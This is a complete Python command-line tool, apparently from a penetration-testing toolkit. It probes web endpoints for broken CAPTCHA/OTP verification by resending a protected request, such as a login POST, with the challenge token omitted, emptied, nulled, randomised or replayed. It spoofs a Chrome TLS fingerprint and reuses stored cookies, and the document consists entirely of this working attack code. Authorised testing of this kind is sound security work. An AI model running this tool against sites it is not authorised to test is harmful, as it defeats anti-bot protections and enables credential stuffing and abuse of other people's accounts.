#!/usr/bin/env python3
"""CAPTCHA/OTP verification bypass probe (no solver): try the protected request
with the challenge token omitted, empty, null, random, or replayed.

The strongest CAPTCHA bug is not a solved image — it is a server that never
verifies the token. This script sends the same request variant by variant and
prints each response so the worker can compare against the protected action.

    captcha_bypass.py --url https://t/login --method POST \
      --body '{"user":"a","pass":"b","g-recaptcha-response":"{token}"}' \
      --token-field g-recaptcha-response --mode suite [--cookie-jar c.json] \
      [--impersonate chrome] [--header 'Origin: https://t'] [--token T]

Modes: omit | empty | null | random | replay (requires --token or --token-file)
       suite runs omit+empty+null+random in one go.
Exit: 0 request(s) sent; 2 transport/usage failure.
Output (stdout): JSON array [{mode, status, sent_body, response_excerpt}].
"""
import argparse
import copy
import json
import os
import random
import re
import string
import sys

try:
    from curl_cffi import requests as creq
except Exception:
    creq = None
try:
    import requests as rq
except Exception:
    rq = None


def load_cookie_file(path):
    if not path or not os.path.exists(path):
        return ""
    try:
        with open(path, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, dict) and isinstance(data.get("cookies"), list):
            items = [(c["name"], c["value"]) for c in data["cookies"] if "name" in c]
        elif isinstance(data, dict):
            items = list(data.items())
        else:
            return ""
        return "; ".join("%s=%s" % (k, v) for k, v in items)
    except Exception:
        return ""


def rand_token(n=80):
    alphabet = string.ascii_letters + string.digits + "_-"
    return "".join(random.choice(alphabet) for _ in range(n))


def render_variant(raw_body, token_field, mode, token, is_json):
    """Return (new_body_str, removed_token) for one bypass variant."""
    if is_json:
        try:
            obj = json.loads(raw_body) if raw_body.strip() else {}
        except Exception:
            return raw_body, False
        obj = copy.deepcopy(obj)
        if mode == "omit":
            obj.pop(token_field, None)
            return json.dumps(obj), True
        if mode == "empty":
            obj[token_field] = ""
        elif mode == "null":
            obj[token_field] = None
        elif mode == "random":
            obj[token_field] = rand_token()
        elif mode == "replay":
            obj[token_field] = token or ""
        return json.dumps(obj), False
    # form-encoded / raw body: regex replace on field or append
    pat = re.compile(r"(^|&)" + re.escape(token_field) + r"=([^&]*)")
    if mode == "omit":
        return pat.sub(lambda m: m.group(1) + "", raw_body).strip("&"), True
    val = {"empty": "", "null": "null", "random": rand_token(), "replay": token or ""}[mode]
    if pat.search(raw_body):
        return pat.sub(lambda m: m.group(1) + token_field + "=" + val, raw_body), False
    sep = "&" if raw_body else ""
    return raw_body + sep + token_field + "=" + val, False


def send(url, method, headers, body, impersonate, timeout):
    h = dict(headers)
    if creq is not None:
        kw = {"headers": h, "timeout": timeout, "allow_redirects": True}
        if body is not None:
            kw["data"] = body
        if impersonate:
            kw["impersonate"] = impersonate
        return creq.request(method, url, **kw)
    if rq is not None:
        return rq.request(method, url, headers=h, data=body, timeout=timeout)
    raise RuntimeError("neither curl_cffi nor requests is installed")


def main():
    ap = argparse.ArgumentParser(description="CAPTCHA/OTP verification bypass probe")
    ap.add_argument("--url", required=True)
    ap.add_argument("--method", default="POST")
    ap.add_argument("--body", default="")
    ap.add_argument("--token-field", default="g-recaptcha-response")
    ap.add_argument("--mode", choices=["omit", "empty", "null", "random", "replay", "suite"], default="suite")
    ap.add_argument("--token", default="")
    ap.add_argument("--header", action="append", default=[])
    ap.add_argument("--cookie-jar", default="")
    ap.add_argument("--impersonate", default="chrome")
    ap.add_argument("--content-type", default="", help="override Content-Type (json|form)")
    ap.add_argument("--timeout", type=float, default=20.0)
    args = ap.parse_args()

    headers = {}
    for h in args.header:
        if ":" in h:
            k, v = h.split(":", 1)
            headers[k.strip()] = v.strip()
    cookie = load_cookie_file(args.cookie_jar)
    if cookie:
        headers["Cookie"] = cookie
    ct = headers.get("Content-Type", "").lower()
    if args.content_type == "json":
        ct = "application/json"
    elif args.content_type == "form":
        ct = "application/x-www-form-urlencoded"
    if not ct:
        ct = "application/json" if args.body.strip().startswith(("{", "[")) else "application/x-www-form-urlencoded"
    headers["Content-Type"] = ct
    is_json = "json" in ct

    modes = ["omit", "empty", "null", "random"] if args.mode == "suite" else [args.mode]
    out = []
    for mode in modes:
        body, removed = render_variant(args.body, args.token_field, mode, args.token, is_json)
        try:
            resp = send(args.url, args.method.upper(), headers, body, args.impersonate or None, args.timeout)
            text = resp.text or ""
            out.append({"mode": mode, "status": resp.status_code, "sent_body": body[:2000], "response_excerpt": text[:1500]})
            print("[captcha_bypass] %s -> %d (%d bytes)" % (mode, resp.status_code, len(text)), file=sys.stderr)
        except Exception as e:
            out.append({"mode": mode, "error": str(e)})
            print("[captcha_bypass] %s transport error: %s" % (mode, e), file=sys.stderr)
            print(json.dumps(out, ensure_ascii=False))
            return 2
    print(json.dumps(out, ensure_ascii=False, indent=1))
    return 0


if __name__ == "__main__":
    sys.exit(main())
